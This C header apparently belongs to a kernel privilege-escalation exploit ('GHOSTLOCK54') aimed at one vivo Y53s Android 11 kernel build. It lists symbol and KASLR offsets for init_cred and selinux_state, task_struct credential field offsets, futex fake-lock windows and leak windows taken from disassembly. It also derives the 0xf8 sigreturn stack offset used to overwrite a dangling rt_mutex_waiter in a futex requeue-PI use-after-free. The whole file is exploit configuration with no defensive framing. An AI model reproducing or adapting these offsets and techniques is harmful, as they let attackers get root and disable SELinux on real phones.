/* kernel_offsets.h - 所有随内核构建变化的偏移（唯一需要随内核修改的文件）
 *
 * 目标内核: 5.4.210-qgki-g00584b632cf5-dirty (vivo Y53s / PD2111 / V2111A / sm4350)
 *           #1 SMP PREEMPT Wed Dec 31 18:37:42 CST 2025
 *           ROM: PD2111_A_5.11.18 (OriginOS Ocean, Android 11)
 * 换内核（同 5.4.x、不同 hash）时只改本文件。
 *
 * 推导方法:
 *   1. OTA 包 boot.img -> 取出 kernel（ARM64 Image, magic 0x91005a4d）
 *   2. vmlinux-to-elf 恢复符号，得到 vmlinux.elf（base 0xffffffc010080000）
 *   3. 符号偏移 = nm 地址 - LINK_TEXT
 *   4. 结构体偏移用反汇编具体函数确认（getuid/geteuid/get_task_cred/proc_pid_status）
 *   5. leak 窗口: 反汇编 proc_pid_status / futex_wait_queue_me / sel_read_enforce，
 *      窗口是相对函数起始的指令偏移
 *   6. futex fake lock 窗口: selinux_state 所在页内未被使用的偏移
 */
#ifndef GHOSTLOCK54_KERNEL_OFFSETS_H
#define GHOSTLOCK54_KERNEL_OFFSETS_H

#include <stdint.h>

/* ---------------- 1. 目标内核标识 ---------------- */
#define KERNEL_VERSION_STR "5.4.210-qgki-g00584b632cf5-dirty"

/* ---------------- 2. 链接地址 / KASLR ---------------- */
#define LINK_TEXT              UINT64_C(0xffffffc010080000)
#define TEXT_BASE_ALIGN_MASK   UINT64_C(0x1fffff)  /* text base 对齐掩码 */
#define TEXT_BASE_OFFSET       UINT64_C(0x80000)   /* text base 修正偏移 */

/* ---------------- 3. 符号偏移（相对 _text） ---------------- */
#define OFF_INIT_TASK              UINT64_C(0x2602540)  /* init_task            0xffffffc012682540 */
#define OFF_INIT_CRED              UINT64_C(0x2611668)  /* init_cred            0xffffffc012691668 */
#define OFF_SELINUX_STATE          UINT64_C(0x27f9000)  /* selinux_state        0xffffffc012879000 */
#define OFF_LOG_BUF                UINT64_C(0x280b10c)  /* __log_buf            0xffffffc01288b10c */
#define OFF_TASK_STATE             UINT64_C(0x52a768)   /* proc_pid_status      0xffffffc0105aa768 */
#define OFF_FUTEX_WAIT_REQUEUE_PI  UINT64_C(0x31e004)   /* futex_wait_queue_me  0xffffffc01039e004 */
#define OFF_SEL_READ_ENFORCE       UINT64_C(0x6932e8)   /* sel_read_enforce$... 0xffffffc0107132e8 */
#define OFF_KALLSYMS_LOOKUP_NAME   UINT64_C(0x32b31c)   /* kallsyms_lookup_name 0xffffffc0103ab31c */

/* ---------------- 4. 结构体偏移 ---------------- */
#define TASK_REAL_CRED_OFF         UINT64_C(0x840)  /* task_struct->real_cred */
#define TASK_CRED_OFF              UINT64_C(0x838)  /* task_struct->cred */
#define CRED_UID_OFF               UINT64_C(0x04)   /* cred->uid */
#define LOG_BUF_ALIGN_MASK         UINT64_C(0xffff) /* __log_buf 页对齐掩码 */

/* selinux_state 页内用于伪造结构的偏移（必须是页内未使用区域） */
#define SELINUX_GHOST_TASK_OFF     UINT64_C(0x20)   /* 伪造 task 指针位置 */
#define SELINUX_FAKE_LOCK_OFF      UINT64_C(0xa00)  /* 首个 fake lock 位置 */

/* ---------------- 5. futex fake lock 窗口（selinux_state + N） ---------------- */
#define FUTEX_FAKE_LOCK_WINDOWS { \
    0xa80, 0xb00, 0xb80, 0xc00, 0xc80, \
    0xd00, 0xd80, 0xe00, 0xe80, 0xf00, \
}

/* ---------------- 6. leak 代码窗口（相对函数起始） ----------------
 *
 * proc_pid_status (0x52a768)  参数: x0=seq_file*, x1=ns, x2=pid, x3=task
 *   +0x2c  mov x19, x0          (m)
 *   +0x30  mov x0,  x3
 *   +0x34  mov x20, x3          <-- x20 = task_struct，此后直到 epilogue 不变
 *   +0x38  mov x25, x2
 *   +0x3c  mov x23, x1
 *   +0xc8  bl  get_task_cred
 *   +0xd0  mov x22, x0          <-- x22 = cred
 *   +0x494 ldr w22, [x8, #0x8]  <-- x22 被复用
 *   +0xa8c ldp x20, x19, [sp,#0x70]  <-- x20 恢复
 * 所以 task 有效区间 [+0x38, +0xa8c)，cred 有效区间 [+0xd4, +0x494)
 */
#define LEAK_TASK_WIN_START        UINT64_C(0x38)
#define LEAK_TASK_WIN_END          UINT64_C(0xa8c)
#define LEAK_CRED_WIN_START        UINT64_C(0xd4)
#define LEAK_CRED_WIN_END          UINT64_C(0x494)

/* futex_wait_queue_me (0x31e004)
 *   +0x00  str x30, [x18], #0x8
 *   +0x04  stp x29, x30, [sp, #-0x60]!
 *   +0x20  sub sp, sp, #0x220
 *   +0x30  mrs x19, SP_EL0
 *   +0x270 add sp, sp, #0x220
 * SP 在 [+0x24, +0x270) 内稳定；取 x31(PERF_REG_ARM64_SP = 31)
 * （注: 该泄漏结果当前未被消费，仅保留接口）
 */
#define LEAK_WAITER_WIN_START      UINT64_C(0x24)
#define LEAK_WAITER_WIN_END        UINT64_C(0x270)
#define LEAK_WAITER_SP_OFF         UINT64_C(0x280)  /* 0x60 帧 + 0x220 局部栈 */

/* sel_read_enforce (0x6932e8)
 *   +0x30  ldr x8, [x0, #0x20]   inode
 *   +0x40  ldr x8, [x8, #0x28]   sb
 *   +0x48  ldr x8, [x8, #0x418]  s_fs_info
 *   +0x54  ldr x8, [x8, #0x78]   <-- 执行后 x8 = selinux_state
 *   +0x58  ldrb w3, [x8, #0x1]   enforcing（x8 不变）
 *   +0x5c  bl  scnprintf          <-- clobber x8
 * 所以 ip 必须落在 [+0x58, +0x5c]，闭区间
 */
#define LEAK_SELINUX_WIN_START     UINT64_C(0x58)
#define LEAK_SELINUX_WIN_END       UINT64_C(0x5c)
#define LEAK_PAGE_MASK             UINT64_C(0xfff)

/* ---------------- 7. waiter 栈偏移 ---------------- */
#define WAITER_FROM_SYSCALL_SP     UINT64_C(0x1d8)

/* ---------------- 8. sigreturn stamp 落点（本内核实测推导） ----------------
 *
 * stamp_waiter() 通过改写用户 sigframe 里 fpsimd_context 的 vregs，让
 * rt_sigreturn 的 restore_fpsimd_context() 把数据拷到自己的内核栈局部
 * struct user_fpsimd_state fpsimd（vregs 在该结构体偏移 0）上。
 * 该局部变量必须正好盖住 Y 线程此前 futex_wait_requeue_pi 留在内核栈上、
 * 已被 remove_waiter() 摘链但 Y->pi_blocked_on 仍指向的 rt_mutex_waiter。
 *
 * 本内核 (5.4.210-qgki-g00584b632cf5-dirty) 反汇编推导：
 *   设 P = 系统调用入口 pt_regs 地址（= 栈顶 - S_FRAME_SIZE 0x140）
 *
 *   futex 路径（__arm64_sys_futex -> do_futex, futex_wait_requeue_pi 内联）:
 *     el0_svc_handler   -0x10
 *     el0_svc_common    -0x40
 *     __arm64_sys_futex -0xc0
 *     do_futex          stp x29,x30,[sp,#-0x60]!  (x29 = sp)
 *     rt_waiter = x29 - 0xc8
 *     => rt_waiter = P - (0x10+0x40+0xc0+0x60+0xc8) = P - 0x238
 *
 *   rt_sigreturn 路径:
 *     el0_svc_handler   -0x10
 *     el0_svc_common    -0x40
 *     __arm64_sys_rt_sigreturn stp x29,x30,[sp,#-0x30]!
 *     restore_sigframe  sub sp, sp, #0x60
 *     restore_fpsimd_context stp x29,x30,[sp,#-0x30]! ; sub sp, sp, #0x220
 *     => local fpsimd = P - (0x10+0x40+0x30+0x60+0x30+0x220) = P - 0x330
 *
 *   落点偏移 = (P - 0x238) - (P - 0x330) = 0xf8
 *   （上游 OPPO 5.4.254 编译产物对应 0x108，帧布局差 0x10，不能照搬）
 */
#define SIGSTAMP_WAITER_OFF        UINT64_C(0xf8)

#endif /* GHOSTLOCK54_KERNEL_OFFSETS_H */
